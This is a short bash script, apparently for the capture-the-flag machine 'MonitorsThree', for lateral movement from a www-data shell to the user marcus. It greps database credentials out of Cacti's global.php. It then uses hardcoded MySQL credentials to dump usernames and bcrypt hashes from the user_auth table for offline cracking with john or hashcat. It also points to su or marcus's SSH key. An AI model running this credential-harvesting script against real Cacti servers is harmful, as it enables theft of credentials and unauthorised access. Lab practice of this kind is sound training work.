#!/usr/bin/env bash
# MonitorsThree: www-data -> marcus (lateral movement). Run ON the target from the www-data shell.
# It prints the Cacti DB credentials and the user_auth bcrypt hashes; you crack marcus's hash
# offline (john/hashcat) and then `su marcus` / use ~/.ssh/id_rsa.
set -uo pipefail

echo "[+] Cacti DB credentials (/var/www/html/cacti/include/global.php):"
grep -E "database_(username|password|default|hostname)" /var/www/html/cacti/include/global.php || \
  echo "[-] could not read global.php (are you www-data?)"

echo
echo "[+] user_auth (bcrypt hashes) — crack marcus offline:"
mysql -u cactiuser -p'cactiuser' cacti -e "SELECT username, password FROM user_auth;" 2>/dev/null \
  || echo "[-] mysql query failed; use the creds printed above (format: mysql -u <user> -p'<pass>' cacti)"
